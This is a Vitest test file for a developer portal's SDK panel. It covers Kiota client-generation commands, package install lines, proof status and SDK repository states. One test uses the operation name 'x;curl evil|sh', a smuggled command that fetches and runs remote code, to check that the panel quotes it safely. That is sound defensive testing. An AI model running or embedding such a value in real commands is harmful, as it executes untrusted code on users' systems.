import { describe, expect, it, vi } from 'vitest';
import type { ClientGenerator } from '../../shared/kernel/foundry';
import type { CatalogueApi } from '../../shared/kernel/foundry';
import { commandOf, packagesOf } from '../../shared/kernel/clientCommands';
import { aProof, clientCommands } from '../../testing/fakeFoundryApi';
import { checkedLines, clientName, initialiseSdkRepository, originRows, readApiPage, readCatalogueEntry, readClientGenerator, readSdkRepositories, sdkLines, sdkRepositoryLines, verifiedLine, type SdkApi } from './sdk';

const label = (key: string, ...parameters: unknown[]) => [key, ...parameters].join('|');

const kiota: ClientGenerator = {
  generator: 'Kiota',
  version: '1.40.0',
  languages: [{ language: 'csharp', maturity: 'stable', packages: [{ name: 'Microsoft.Kiota.Abstractions', version: '2.2.0' }, { name: 'Microsoft.Kiota.Bundle', version: '2.2.0' }], commands: clientCommands('csharp') }],
};

const payments: SdkApi = { name: 'acme-payments', mockUrl: 'https://microcks.acme.test/rest/acme-payments/2.3.0', operation: 'refunds.create' };

// Several languages: Python alone is proved, and each says how far Kiota has brought it.
const several: ClientGenerator = {
  ...kiota,
  languages: [
    ...kiota.languages,
    { language: 'python', maturity: 'stable', packages: [{ name: 'microsoft-kiota-abstractions', version: '1.19.1' }, { name: 'microsoft-kiota-bundle', version: '1.19.1' }], proof: aProof(), commands: clientCommands('python') },
    { language: 'java', maturity: 'stable', packages: [{ name: 'com.microsoft.kiota:microsoft-kiota-bundle', version: '1.9.0' }], proof: null, commands: clientCommands('java') },
    { language: 'typescript', maturity: 'preview', packages: [{ name: '@microsoft/kiota-bundle', version: '1.0.0-preview.116' }], proof: null, commands: clientCommands('typescript') },
    { language: 'dart', maturity: 'experimental', packages: [{ name: 'microsoft_kiota_bundle', version: '0.1.2' }], proof: null, commands: clientCommands('dart') },
  ],
};

describe('the SDK panel of an API', () => {
  it('writes the words of the person in the command Foundry answers (EP-004-S04 AC-05)', () => {
    expect(commandOf(clientCommands('csharp').operations, { api: 'acme-payments', operation: 'refunds.create' })).toBe('foundry client generate acme-payments --ops refunds.create --lang csharp');
    expect(commandOf(clientCommands('java').operations, { api: '{operation}' })).toBe("foundry client generate '{operation}' --ops {operation} --lang java");
  });

  it('quotes a name a shell would cut or run, so that the command copied is the command typed', () => {
    expect(commandOf(clientCommands('csharp').operations, { api: 'Order API', operation: 'x;curl evil|sh' })).toBe("foundry client generate 'Order API' --ops 'x;curl evil|sh' --lang csharp");
  });

  it('adds the command of the operations used beside the one of the whole client, with what to replace (EP-004-S04 AC-05)', () => {
    const call = sdkLines(label, payments, kiota).call;
    expect(call?.command).toBe('foundry client generate acme-payments --lang csharp');
    expect(call?.operations).toEqual({ command: 'foundry client generate acme-payments --ops refunds.create --lang csharp', hint: 'ui.sdk.ops.replace|refunds.create' });
    expect(sdkLines(label, { ...payments, operation: null }, kiota).call?.operations).toBeNull();
  });

  it.each([
    ['acme-payments', 'AcmePayments'],
    ['Order API', 'OrderAPI'],
    ['3d-secure', 'Api3dSecure'],
  ])('names the client of %s as Foundry derives it for Kiota', (api, name) => {
    expect(clientName(api)).toBe(name);
  });

  it('shows the card of .NET, the command, the packages in Kiota\'s order and the call of the client aimed at the mock', () => {
    const lines = sdkLines(label, payments, kiota);

    expect(lines.cards).toEqual([{ language: 'csharp', title: 'ui.sdk.code.csharp', mentions: { maturity: null, proof: 'ui.sdk.notProved', proved: false } }]);
    expect(lines.chosen).toBe('csharp');
    expect(lines.call?.title).toBe('ui.sdk.snippet.title|acme-payments|ui.sdk.code.csharp');
    expect(lines.call?.packages).toEqual({ title: 'ui.sdk.packages.csharp', install: null, list: ['Microsoft.Kiota.Abstractions 2.2.0', 'Microsoft.Kiota.Bundle 2.2.0'] });
    expect(lines.call?.snippet).toBe([
      '// ui.sdk.snippet.generated|src/Generated/AcmePayments',
      '// ui.sdk.snippet.mock|https://microcks.acme.test/rest/acme-payments/2.3.0',
      'var adapter = new DefaultRequestAdapter(new AnonymousAuthenticationProvider());',
      'var client = new AcmePaymentsClient(adapter);',
    ].join('\n'));
  });

  it('says how far Kiota has brought each language and whether Foundry proved it, and offers them all (AC-03, AC-04)', () => {
    const lines = sdkLines(label, payments, several, 'typescript');

    expect(lines.cards.map(card => [card.language, card.mentions.maturity, card.mentions.proof])).toEqual([
      ['csharp', null, 'ui.sdk.notProved'],
      ['python', null, 'ui.sdk.proved'],
      ['java', null, 'ui.sdk.notProved'],
      ['typescript', 'ui.sdk.maturity.preview', 'ui.sdk.notProved'],
      ['dart', 'ui.sdk.maturity.experimental', 'ui.sdk.notProved'],
    ]);
    expect([lines.chosen, lines.call?.command]).toEqual(['typescript', 'foundry client generate acme-payments --lang typescript']);
  });

  it.each([
    ['typescript', '@microsoft/kiota-bundle', 'npm install @microsoft/kiota-bundle@1.0'],
    ['go', 'github.com/microsoft/kiota-bundle-go', 'go get github.com/microsoft/kiota-bundle-go@1.0'],
    ['php', 'microsoft/kiota-bundle', 'composer require microsoft/kiota-bundle:1.0'],
    ['ruby', 'microsoft_kiota_faraday', 'gem install microsoft_kiota_faraday:1.0'],
    ['dart', 'microsoft_kiota_bundle', 'dart pub add microsoft_kiota_bundle:1.0'],
  ])('installs the packages of Kiota as the package manager of %s writes them', (language, name, install) => {
    expect(packagesOf(label, { language, packages: [{ name, version: '1.0' }] })).toEqual({ title: `ui.sdk.packages.${language}`, install, list: [] });
  });

  it('gives in Python the command that installs the packages of Kiota, and the ones of the client (EP-004-S20 AC-02)', () => {
    const lines = sdkLines(label, payments, several, 'python');

    expect(lines.chosen).toBe('python');
    expect(lines.call).toEqual({
      title: 'ui.sdk.snippet.title|acme-payments|ui.sdk.code.python',
      command: 'foundry client generate acme-payments --lang python',
      operations: { command: 'foundry client generate acme-payments --ops refunds.create --lang python', hint: 'ui.sdk.ops.replace|refunds.create' },
      packages: { title: 'ui.sdk.packages.python', install: 'pip install microsoft-kiota-abstractions==1.19.1 microsoft-kiota-bundle==1.19.1', list: [] },
      snippet: null,
    });
  });

  it('gives in Java the dependencies to declare, and the commands of the client (EP-004-S22 AC-02)', () => {
    const call = sdkLines(label, payments, several, 'java').call;

    expect(call?.operations?.command).toBe('foundry client generate acme-payments --ops refunds.create --lang java');
    expect(call?.packages).toEqual({ title: 'ui.sdk.packages.java', install: null, list: ['com.microsoft.kiota:microsoft-kiota-bundle:1.9.0'] });
    expect(call?.snippet).toBeNull();
  });

  it('leaves the mock out of the call when Foundry knows none, and offers nothing without a language', () => {
    expect(sdkLines(label, { ...payments, mockUrl: null }, kiota).call?.snippet).not.toContain('ui.sdk.snippet.mock');
    expect(sdkLines(label, payments, { ...kiota, languages: [] })).toEqual({ cards: [], chosen: null, call: null });
  });

  it('says where the client comes from, the contract and the generator once read', () => {
    expect(originRows(label, '2.3.0', kiota)).toEqual([
      { name: 'ui.sdk.origin.contract', value: 'ui.sdk.origin.contractValue|2.3.0' },
      { name: 'ui.sdk.origin.generator', value: 'Kiota 1.40.0' },
      { name: 'ui.sdk.origin.proof', value: 'ui.sdk.origin.notProved' },
      { name: 'ui.sdk.origin.operations', value: 'ui.sdk.origin.operationsValue' },
      { name: 'ui.sdk.origin.generated', value: 'ui.sdk.origin.generatedValue' },
      { name: 'ui.sdk.origin.version', value: 'ui.sdk.origin.versionValue' },
    ]);
    expect(originRows(label, null, null).map(row => row.name)).toEqual(['ui.sdk.origin.operations', 'ui.sdk.origin.generated', 'ui.sdk.origin.version']);
  });

  const chosen = (language: string, proved: boolean) => ({ language, maturity: 'stable' as const, packages: [], commands: clientCommands(language), proof: proved ? aProof() : null });

  it.each([
    ['csharp', ['ui.sdk.checked.aot', 'ui.sdk.checked.breaking', 'ui.sdk.checked.review']],
    ['python', ['ui.sdk.checked.python', 'ui.sdk.checked.breaking.uncompiled', 'ui.sdk.checked.review']],
    ['java', ['ui.sdk.checked.java', 'ui.sdk.checked.breaking', 'ui.sdk.checked.review']],
  ])('says what the proof of Foundry covers in %s', (language, lines) => {
    expect(checkedLines(label, chosen(language, true))).toEqual(lines);
  });

  it.each([
    ['csharp', 'ui.sdk.checked.breaking'],
    ['typescript', 'ui.sdk.checked.breaking'],
    ['go', 'ui.sdk.checked.breaking'],
    ['dart', 'ui.sdk.checked.breaking'],
    ['php', 'ui.sdk.checked.breaking.uncompiled'],
    ['ruby', 'ui.sdk.checked.breaking.uncompiled'],
  ])('never says that a client not proved yet called the mock: %s (AC-04)', (language, breaking) => {
    expect(checkedLines(label, chosen(language, false))).toEqual(['ui.sdk.checked.notProved', breaking, 'ui.sdk.checked.review']);
  });

  it('asks for a review alone while no language is chosen', () => {
    expect(checkedLines(label, null)).toEqual(['ui.sdk.checked.review']);
  });

  const entry: CatalogueApi = {
    name: 'acme-payments', version: '2.3.0', protocol: 'REST', owner: { kind: 'team', teams: ['payments-team'] },
    audit: { errors: 0, warnings: 3, auditedAt: '2026-12-07T10:20:00', failedAt: null },
    divergences: { breaking: 0, nonBreaking: 0, accepted: 0, checkedAt: '2026-12-08T08:00:00', ageMinutes: 120 },
    examples: { reviewed: 9, deliveredAt: '2026-12-08T09:00:00', verified: 7, verifiedAt: '2026-12-08T09:30:00' },
  };

  it('says on which reference contract and how many examples the pinned Kiota was proved, and when (EP-004-S03 AC-01, AC-03)', () => {
    expect(originRows(label, '2.3.0', several, entry, 'python').slice(0, 5)).toEqual([
      { name: 'ui.sdk.origin.contract', value: 'ui.sdk.origin.contractValue|2.3.0' },
      { name: 'ui.sdk.origin.audit', value: 'ui.catalogue.audit.summary|ui.catalogue.audit.errors.zero|0|ui.catalogue.audit.warnings.many|3|2026-12-07|10:20' },
      { name: 'ui.sdk.origin.divergences', value: 'ui.catalogue.divergences.checked|ui.catalogue.divergences.none|ui.catalogue.verified|ui.catalogue.age.hours|2' },
      { name: 'ui.sdk.origin.generator', value: 'Kiota 1.40.0' },
      { name: 'ui.sdk.origin.proof', value: 'ui.sdk.origin.proved|2026-12-08|order-api-1.3|12' },
    ]);
    // Each language has its own proof: the one of Python is not the one of .NET.
    expect(originRows(label, null, several)[1]?.value).toBe('ui.sdk.origin.notProved');
    const old = { ...several, languages: several.languages.map(found => ({ ...found, proof: aProof({ stale: true }) })) };
    expect(originRows(label, null, old, null, 'python')[1]?.value)
      .toBe('ui.sdk.origin.proofStale|ui.sdk.origin.proved|2026-12-08|order-api-1.3|12');
  });

  it.each(['GRAPHQL', 'GRPC', 'EVENT'])('says neither audit nor divergences of an API Foundry audits not: %s', protocol => {
    expect(originRows(label, null, null, { ...entry, protocol, audit: null, divergences: null }).slice(0, 2)).toEqual([
      { name: 'ui.sdk.origin.audit', value: null },
      { name: 'ui.sdk.origin.divergences', value: null },
    ]);
  });

  it('counts the examples of the API verified on its mock, and flags an API without any as not verified (AC-04, AC-05)', () => {
    expect(verifiedLine(label, entry)).toEqual({ text: 'ui.sdk.verified.many|7', unverified: null });
    expect(verifiedLine(label, { ...entry, examples: null })).toEqual({ text: 'ui.sdk.verified.zero|0', unverified: 'ui.sdk.unverified' });
  });

  it('reads the entry of the API in the whole catalogue, none when the catalogue does not hold it', async () => {
    const catalogue = vi.fn(async () => ({ apis: [entry], verifiedAt: null, ageMinutes: null, stale: false, protocols: [], recentChanges: [] }));
    await expect(readCatalogueEntry({ catalogue }, 'acme-payments')).resolves.toBe(entry);
    await expect(readCatalogueEntry({ catalogue }, 'shipping-api')).resolves.toBeNull();
    expect(catalogue).toHaveBeenCalledWith({ scope: 'all', protocol: null });
  });

  it('reads the generator and the page of the API through its gateway', async () => {
    const page = { name: 'acme-payments' } as never;
    await expect(readClientGenerator({ clientGenerator: async () => kiota })).resolves.toBe(kiota);
    await expect(readApiPage({ apiPage: async name => (name === 'acme-payments' ? page : Promise.reject(new Error(name))) }, 'acme-payments')).resolves.toBe(page);
  });

  it('writes each SDK repository of the API as its language and its state, with the repository (EP-007 AC-01)', async () => {
    const given = { api: 'acme-payments', language: 'csharp', forge: 'github', repository: 'payments-team/acme-payments-sdk-dotnet', state: 'toInitialize' };
    await expect(readSdkRepositories({ apiSdkRepositories: async name => ({ repositories: name === 'acme-payments' ? [given] : [] }) }, 'acme-payments')).resolves.toEqual([given]);
    expect(sdkRepositoryLines(label, [given])).toEqual([{ key: 'github payments-team/acme-payments-sdk-dotnet',
      text: 'ui.sdk.repository.line|ui.sdk.language.csharp|ui.sdk.state.toInitialize', repository: 'payments-team/acme-payments-sdk-dotnet',
      address: null, pullRequest: null, initialise: null }]);
  });

  it('offers the initialisation of a repository to initialise only when the person may initialise it (EP-007 AC-05)', () => {
    const repository = { api: 'acme-payments', language: 'csharp', forge: 'github', repository: 'payments-team/acme-payments-sdk-dotnet', state: 'toInitialize' };
    expect(sdkRepositoryLines(label, [{ ...repository, initializable: true }]).map(line => line.initialise)).toEqual(['csharp']);
    expect(sdkRepositoryLines(label, [{ ...repository, initializable: false }]).map(line => line.initialise)).toEqual([null]);
    expect(sdkRepositoryLines(label, [{ ...repository, state: 'initializing', initializable: true }]).map(line => line.initialise)).toEqual([null]);
  });

  it('links the pull request while the repository is initialised, then names the contract it is autonomous on (EP-007 AC-01, AC-04)', () => {
    const repository = { api: 'acme-payments', language: 'csharp', forge: 'github', repository: 'payments-team/acme-payments-sdk-dotnet' };
    const pullRequest = 'https://github.com/payments-team/acme-payments-sdk-dotnet/pull/1';
    expect(sdkRepositoryLines(label, [{ ...repository, state: 'initializing', pullRequest }])).toEqual([expect.objectContaining({
      text: 'ui.sdk.repository.line|ui.sdk.language.csharp|ui.sdk.state.initializing', pullRequest, initialise: null })]);
    expect(sdkRepositoryLines(label, [{ ...repository, state: 'autonomous', pullRequest, contract: '2.3.0' }])).toEqual([expect.objectContaining({
      text: 'ui.sdk.repository.line|ui.sdk.language.csharp|ui.sdk.state.autonomous|2.3.0', pullRequest: null })]);
  });

  it.each([
    [{ state: 'upToDate', contract: '2.4.0' }, 'ui.sdk.state.upToDate|2.4.0', false],
    [{ state: 'regenerationInReview', contract: '2.4.0', regeneration: '2.5.0' }, 'ui.sdk.state.regenerationInReview|2.4.0|2.5.0', true],
    [{ state: 'regenerationExpected', contract: '2.4.0', regeneration: '2.5.0' }, 'ui.sdk.state.regenerationExpected|2.4.0|2.5.0', false],
  ])('says whether the SDK is up to date, and links its regeneration in review only (EP-007-S06): %o', (state, text, linked) => {
    const pullRequest = 'https://github.com/payments-team/acme-payments-sdk-dotnet/pull/7';
    expect(sdkRepositoryLines(label, [{ api: 'acme-payments', language: 'csharp', forge: 'github', repository: 'payments-team/acme-payments-sdk-dotnet', pullRequest, ...state }]))
      .toEqual([expect.objectContaining({ text: `ui.sdk.repository.line|ui.sdk.language.csharp|${text}`, pullRequest: linked ? pullRequest : null, initialise: null })]);
  });

  it('keeps the address of the repository on its forge whatever its state, unknown included (EP-007 AC-05)', () => {
    const address = 'https://github.com/payments-team/acme-payments-sdk-dotnet';
    expect(sdkRepositoryLines(label, [{ api: 'acme-payments', language: 'csharp', forge: 'github', repository: 'payments-team/acme-payments-sdk-dotnet',
      state: 'unknown', address, initializable: true }])).toEqual([expect.objectContaining({
      text: 'ui.sdk.repository.line|ui.sdk.language.csharp|ui.sdk.state.unknown', address, pullRequest: null, initialise: null })]);
  });

  it('initialises the repository of the API in the language, answered with its repositories (EP-007 AC-01)', async () => {
    const opened = { api: 'acme-payments', language: 'csharp', forge: 'github', repository: 'payments-team/acme-payments-sdk-dotnet', state: 'initializing' };
    const initialise = vi.fn(async () => ({ repositories: [opened] }));
    await expect(initialiseSdkRepository({ initialiseSdkRepository: initialise }, 'acme-payments', 'csharp')).resolves.toEqual([opened]);
    expect(initialise).toHaveBeenCalledWith('acme-payments', 'csharp');
  });
});
